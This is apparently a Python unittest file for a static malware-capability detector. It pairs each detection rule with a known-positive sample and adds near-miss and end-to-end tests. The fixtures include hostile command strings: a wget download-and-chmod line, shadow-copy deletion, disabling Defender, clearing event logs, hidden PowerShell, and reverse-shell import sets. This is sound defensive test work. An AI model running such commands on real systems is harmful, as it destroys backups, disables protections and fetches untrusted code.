"""Stage 1e tests: capability rules (known answers), capabilities.py and summary.py."""
import re
import unittest
from pathlib import Path

from builders import build_elf, build_pe
import rule_examples_0_8_0  # noqa: E402
from forensicsre.engines.binary import capabilities, elf, pe, strings, summary
from forensicsre.engines.rules import load_rule_packs

PROJECT = Path(__file__).resolve().parent.parent
RULES = load_rule_packs(PROJECT, only=["capabilities-core"])

# One known-positive example per rule: rule id -> (scope, data, features).
EXAMPLES = {
    # Rule pack 0.7.0 (G10, re-11)
    "win.persist.wmi_event": ("pe", b"__EventFilter CommandLineEventConsumer", {}),
    "win.persist.winlogon": ("pe", b"Windows NT\\CurrentVersion\\Winlogon\0Userinit\0", {"import": ["RegSetValueExW"]}),
    "win.persist.image_options": ("pe", b"Image File Execution Options\0Debugger\0", {"import": ["RegSetValueExW"]}),
    "win.persist.appinit": ("pe", b"AppInit_DLLs", {"import": ["RegSetValueExA"]}),
    "win.credentials.browser": ("pe", b"User Data\\Default\\Login Data", {"import": ["CryptUnprotectData"]}),
    "win.credentials.manager": ("pe", b"", {"import": ["CredEnumerateW"]}),
    "win.evasion.firewall": ("pe", b"netsh advfirewall set x", {}),
    "win.evasion.amsi": ("pe", b"AmsiScanBuffer", {"import": ["VirtualProtect"], "export": []}),
    "win.impact.raw_disk": ("pe", b"\\\\.\\PhysicalDrive0", {"import": ["WriteFile", "CreateFileW"]}),
    "win.privilege.token_theft": ("pe", b"", {"import": ["OpenProcess", "OpenProcessToken", "DuplicateTokenEx", "CreateProcessWithTokenW"]}),
    "win.discovery.shares": ("pe", b"", {"import": ["NetShareEnum"]}),
    "win.collect.microphone": ("pe", b"", {"import": ["waveInOpen", "waveInStart"]}),
    "elf.evasion.memory_file": ("elf", b"", {"import": ["memfd_create", "fexecve"]}),
    "elf.evasion.protection_off": ("elf", b"setenforce 0", {}),
    "elf.persist.kernel_module": ("elf", b"", {"import": ["finit_module"]}),
    "elf.discovery.docker_socket": ("elf", b"unix:///var/run/docker.sock", {}),
    "any.net.chat_service": ("file", b"https://api.telegram.org/bot1:x/getMe", {}),
    "win.inject.remote_thread": ("pe", b"", {"import": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"]}),
    "win.inject.apc": ("pe", b"", {"import": ["WriteProcessMemory", "QueueUserAPC"]}),
    "win.inject.hollowing": ("pe", b"", {"import": ["NtUnmapViewOfSection", "SetThreadContext", "WriteProcessMemory"]}),
    "win.persist.run_key": ("pe", b"Software\\Microsoft\\Windows\\CurrentVersion\\Run", {"import": ["RegSetValueExW"]}),
    # Rule pack 0.2.0 (G6 P2/P6): examples of changed and new rules. Each changed rule also has a
    # must-fire and a must-not-fire test in tests/test_g6_rules_0_2_0.py.
    "win.persist.service": ("pe", b"sc create updater binPath= C:\\x.exe", {}),
    "win.persist.service_api": ("pe", b"", {"import": ["CreateServiceW"]}),
    "win.net.sockets": ("pe", b"", {"library": ["ws2_32.dll", "ws2_32"]}),
    "win.exec.powershell_mention": ("pe", b"powershell.exe Get-Date", {"import": ["CreateProcessW"]}),
    "win.credentials.dump_names_mention": ("pe", b"lsass MiniDumpWriteDump comsvcs.dll", {"import": []}),
    "win.evasion.clear_event_logs_api": ("pe", b"", {"import": ["ClearEventLogW"]}),
    "win.persist.scheduled_task": ("pe", b"schtasks /create /tn updater", {}),
    "win.net.http": ("pe", b"", {"import": ["InternetOpenW"]}),
    "win.net.download": ("pe", b"", {"import": ["URLDownloadToFileW"]}),
    "win.crypto.api": ("pe", b"", {"import": ["CryptEncrypt"]}),
    "win.discovery.files": ("pe", b"", {"import": ["FindFirstFileW", "FindNextFileW"]}),
    "win.impact.ransomware_pattern": ("pe", b"vssadmin delete shadows",
                                      {"import": ["CryptEncrypt", "FindFirstFileW", "FindNextFileW"]}),
    "win.anti.debug": ("pe", b"", {"import": ["CheckRemoteDebuggerPresent"]}),
    "win.anti.vm": ("pe", b"VBoxService ... vmtoolsd", {}),
    "win.collect.keylogger": ("pe", b"", {"import": ["SetWindowsHookExW", "GetAsyncKeyState", "MapVirtualKeyW"]}),
    "win.collect.screen": ("pe", b"", {"import": ["BitBlt", "GetDesktopWindow", "CreateCompatibleBitmap"]}),
    "win.collect.clipboard": ("pe", b"", {"import": ["OpenClipboard", "GetClipboardData"]}),
    "win.discovery.processes": ("pe", b"", {"import": ["CreateToolhelp32Snapshot", "Process32FirstW"]}),
    "win.privilege.debug": ("pe", b"SeDebugPrivilege", {"import": ["AdjustTokenPrivileges"]}),
    "win.credentials.lsass_dump": ("pe", b"lsass.exe", {"import": ["MiniDumpWriteDump"]}),
    "win.evasion.dynamic_api": ("pe", b"", {"import": ["GetProcAddress", "LoadLibraryA"], "import_count": 2}),
    "win.evasion.packed": ("pe", b"", {"anomaly": ["packer_section_name"], "import_count": 50,
                                       "max_section_entropy": 5.0}),
    "win.exec.powershell": ("pe", b"powershell -nop -w hidden", {"import": ["CreateProcessW"]}),
    "win.exec.cmd": ("pe", b"cmd.exe /c whoami", {"import": ["CreateProcessW"]}),
    "win.evasion.disable_defender": ("pe", b"Set-MpPreference -DisableRealtimeMonitoring $true", {}),
    "win.evasion.clear_event_logs": ("pe", b"wevtutil cl Security", {}),
    "win.evasion.self_delete": ("pe", b'cmd.exe /c ping 127.0.0.1 -n 2 & del "a.exe"', {}),
    "win.privilege.uac_bypass": ("pe", b"Software\\Classes\\ms-settings\\shell\\open\\command", {}),
    "any.net.sockets": ("elf", b"", {"import": ["socket", "connect"]}),
    "any.indicators.network": ("file", b"", {"urls": 1, "ips": 0}),
    "any.net.tor": ("file", b"see http://abcdefghijklmnop.onion/pay", {}),
    "any.impact.ransom_note": ("file", b"YOUR FILES HAVE BEEN ENCRYPTED", {}),
    "any.impact.delete_backups": ("file", b"vssadmin.exe Delete Shadows /all /quiet", {}),
    "any.obfuscation.base64": ("file", b"", {"base64_blobs": 5}),
    "any.impact.cryptominer": ("file", b"-o stratum+tcp://pool.example:3333", {}),
    "any.impact.cryptominer_mention": ("file", b"start xmrig.exe --config=c.json", {}),   # 0.3.0 (G6 6d-2)
    "any.embedded.windows_program": ("file", b"xxThis program cannot be run in DOS mode", {}),
    "elf.exec.reverse_shell": ("elf", b"/bin/sh", {"import": ["dup2", "connect", "execve"]}),
    # Rule pack 0.4.0 (G6 6e-3, S2): a bind shell also needs a shell path.
    "elf.exec.bind_shell": ("elf", b"/bin/sh", {"import": ["bind", "listen", "accept", "dup2", "execl"]}),
    # Rule pack 0.4.0 (G6 6e-3, S3): small program (1 to 40 imports) with a shell combination.
    "elf.exec.compact_remote_shell": ("elf", b"/bin/sh", {"import": ["dup2", "connect", "execve"],
                                                          "import_count": 3}),
    "elf.persist.cron": ("elf", b"/etc/crontab", {}),
    "elf.persist.systemd": ("elf", b"/etc/systemd/system/x.service [Service]", {}),
    "elf.persist.ld_preload": ("elf", b"/etc/ld.so.preload", {}),
    # Rule pack 0.5.0 (G6 6e-5): L1b and N1.
    "elf.evasion.libc_hooks": ("elf", b"", {"import": ["dlsym"], "export": ["readdir", "readdir64"]}),
    "elf.evasion.preload_rootkit": ("elf", b"/etc/ld.so.preload", {"import": ["dlsym"],
                                                                   "export": ["readdir", "readdir64"]}),
    "elf.net.connect": ("elf", b"", {"import": ["socket", "connect", "getaddrinfo"]}),
    "elf.net.accept": ("elf", b"", {"import": ["socket", "bind", "listen", "accept"]}),
    "elf.persist.ssh_keys": ("elf", b"/root/.ssh/authorized_keys", {}),
    "elf.anti.debug": ("elf", b"", {"import": ["ptrace"]}),
    "elf.evasion.clear_history": ("elf", b"unset HISTFILE", {}),
    "elf.evasion.packed": ("elf", b"", {"anomaly": ["packer_upx"], "max_section_entropy": 0}),
    "elf.net.download_exec": ("elf", b"wget http://x/a -O /tmp/a; chmod +x /tmp/a", {}),
    "elf.credentials.shadow": ("elf", b"/etc/shadow", {}),
}
EXAMPLES.update(rule_examples_0_8_0.EXAMPLES)                         # 0.8.0 (reva-final-10)


def fired(scope, data=b"", features=None):
    return {m["id"] for m in RULES.match(data, features=features or {}, scope=scope)["matches"]}


class PackTests(unittest.TestCase):
    def test_pack_loads_cleanly(self):
        self.assertEqual(RULES.warnings, [])
        self.assertEqual(RULES.sources[0]["pack"], "capabilities-core")
        self.assertGreaterEqual(len(RULES), 30)

    def test_every_rule_has_a_known_answer(self):
        self.assertEqual(sorted(EXAMPLES), sorted(r.meta["id"] for r in RULES.rules))

    def test_every_rule_fires_on_its_example(self):
        for rid, (scope, data, feats) in EXAMPLES.items():
            with self.subTest(rule=rid):
                self.assertIn(rid, fired(scope, data, feats))

    def test_titles_are_plain_statements(self):
        for r in RULES.rules:
            self.assertLessEqual(len(r.meta["title"]), 100, r.meta["id"])
            self.assertNotRegex(r.meta["title"].lower(), r"\bmalicious\b|\bsafe\b", r.meta["id"])


class NearMissTests(unittest.TestCase):
    """Things that look similar but must NOT fire."""

    def test_isdebuggerpresent_alone_is_ignored(self):
        self.assertNotIn("win.anti.debug", fired("pe", features={"import": ["IsDebuggerPresent"]}))

    def test_partial_injection_set(self):
        self.assertNotIn("win.inject.remote_thread",
                         fired("pe", features={"import": ["VirtualAllocEx", "CreateRemoteThread"]}))

    def test_crypto_alone_is_not_ransomware(self):
        ids = fired("pe", features={"import": ["CryptEncrypt", "FindFirstFileW", "FindNextFileW"]})
        self.assertIn("win.crypto.api", ids)
        self.assertNotIn("win.impact.ransomware_pattern", ids)

    def test_single_words(self):
        self.assertNotIn("any.impact.ransom_note", fired("file", b"click to decrypt"))
        self.assertNotIn("win.anti.vm", fired("pe", b"VBoxService"))
        self.assertNotIn("any.impact.delete_backups", fired("file", b"vssadmin list shadows"))

    def test_big_import_table_is_not_dynamic_api(self):
        feats = {"import": ["GetProcAddress", "LoadLibraryW"], "import_count": 200}
        self.assertNotIn("win.evasion.dynamic_api", fired("pe", features=feats))

    def test_scope_keeps_windows_rules_off_linux_files(self):
        self.assertNotIn("win.inject.apc", fired("elf", features={"import": ["WriteProcessMemory", "QueueUserAPC"]}))

    def test_plain_program_has_no_high_findings(self):
        feats = {"import": ["CreateFileW", "ReadFile", "WriteFile", "CloseHandle", "GetLastError", "HeapAlloc",
                            "IsDebuggerPresent", "GetProcAddress", "LoadLibraryExW"],
                 "import_count": 120, "max_section_entropy": 6.3, "anomaly": [], "urls": 0, "ips": 0,
                 "base64_blobs": 0}
        self.assertEqual(fired("pe", b"Hello, world", feats), set())


class EndToEndTests(unittest.TestCase):
    def run_all(self, data, parser):
        parsed = parser.parse(data)
        found = strings.extract(data)
        caps = capabilities.analyze(data, parsed, found, ruleset=RULES)
        return parsed, found, caps, summary.summarize(parsed, found, caps)

    def test_injecting_pe(self):
        payload = "vssadmin delete shadows /all /quiet".encode("utf-16-le")
        data = build_pe(sections=[{"name": ".text", "data": b"\xc3" * 64, "chars": 0x60000020},
                                  {"name": ".data", "data": payload, "chars": 0xC0000040}],
                        imports=[("KERNEL32.dll", ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread",
                                                   "OpenProcess", "CloseHandle"])])
        parsed, found, caps, summ = self.run_all(data, pe)
        ids = [c["id"] for c in caps["capabilities"]]
        self.assertIn("win.inject.remote_thread", ids)
        self.assertIn("any.impact.delete_backups", ids)
        self.assertEqual(caps["scope"], "pe")
        inject = next(c for c in caps["capabilities"] if c["id"] == "win.inject.remote_thread")
        self.assertIn("imports virtualallocex", inject["why"])
        backups = next(c for c in caps["capabilities"] if c["id"] == "any.impact.delete_backups")
        self.assertTrue(any(w.startswith('contains "vssadmin"') for w in backups["why"]))
        self.assertEqual(summ["attention"], "high")
        self.assertIn("did not run the file (static analysis only)", summ["not_checked"])
        # Sorted most severe first.
        order = [capabilities.SEVERITY_ORDER[c["severity"]] for c in caps["capabilities"]]
        self.assertEqual(order, sorted(order))

    def test_reverse_shell_elf(self):
        data = build_elf(imports=("socket", "connect", "dup2", "execve", "__stack_chk_fail"),
                         text=b"\x90" * 16 + b"/bin/sh\x00")
        parsed, found, caps, summ = self.run_all(data, elf)
        ids = {c["id"] for c in caps["capabilities"]}
        self.assertIn("elf.exec.reverse_shell", ids)
        self.assertIn("any.net.sockets", ids)
        self.assertEqual(caps["scope"], "elf")
        self.assertTrue(any("Built-in protections: NX yes, PIE yes" in line for line in summ["lines"]))

    def test_clean_pe(self):
        data = build_pe(imports=[("KERNEL32.dll", ["CreateFileW", "ReadFile", "WriteFile", "CloseHandle",
                                                   "GetLastError"])])
        _p, _f, caps, summ = self.run_all(data, pe)
        self.assertEqual(caps["capabilities"], [])
        self.assertEqual(summ["attention"], "none found")
        self.assertIn("does not mean the file is safe", summ["attention_text"])
        self.assertTrue(any("ASLR on" in line for line in summ["lines"]))

    def test_packed_pe_is_mentioned(self):
        data = build_pe(sections=[
            {"name": "UPX0", "data": b"", "vsize": 0x8000, "rawsize": 0, "chars": 0xE0000080},
            {"name": "UPX1", "data": bytes(range(256)) * 16, "chars": 0xE0000040},
        ], entry=0x9000, imports=[("KERNEL32.DLL", ["LoadLibraryA", "GetProcAddress"])])
        _p, _f, caps, summ = self.run_all(data, pe)
        ids = {c["id"] for c in caps["capabilities"]}
        self.assertIn("win.evasion.packed", ids)
        self.assertIn("win.evasion.dynamic_api", ids)
        self.assertTrue(any("looks packed" in line for line in summ["lines"]))

    def test_not_a_program(self):
        data = b"Your files have been encrypted. Send bitcoin to http://abcdefghijklmnop.onion/"
        parsed, found, caps, summ = self.run_all(data, pe)
        self.assertFalse(parsed["ok"])
        self.assertEqual(caps["scope"], "file")
        ids = {c["id"] for c in caps["capabilities"]}
        self.assertTrue({"any.impact.ransom_note", "any.net.tor", "any.indicators.network"} <= ids)
        self.assertIn("not readable as a Windows or Linux program", summ["lines"][0])
        self.assertTrue(any("only byte and text rules ran" in n for n in summ["not_checked"]))

    def test_summary_never_claims_safe_or_malicious(self):
        for data, parser in ((build_pe(), pe), (build_elf(), elf), (b"plain text", pe)):
            _p, _f, _c, summ = self.run_all(data, parser)
            text = summary.render_text(summ).lower()
            self.assertNotIn("malicious", text)
            for m in re.finditer(r"safe", text):
                self.assertIn("does not mean the file is safe", text[max(0, m.start() - 40):m.end()])
            self.assertIn("not proof", text)


if __name__ == "__main__":
    unittest.main()
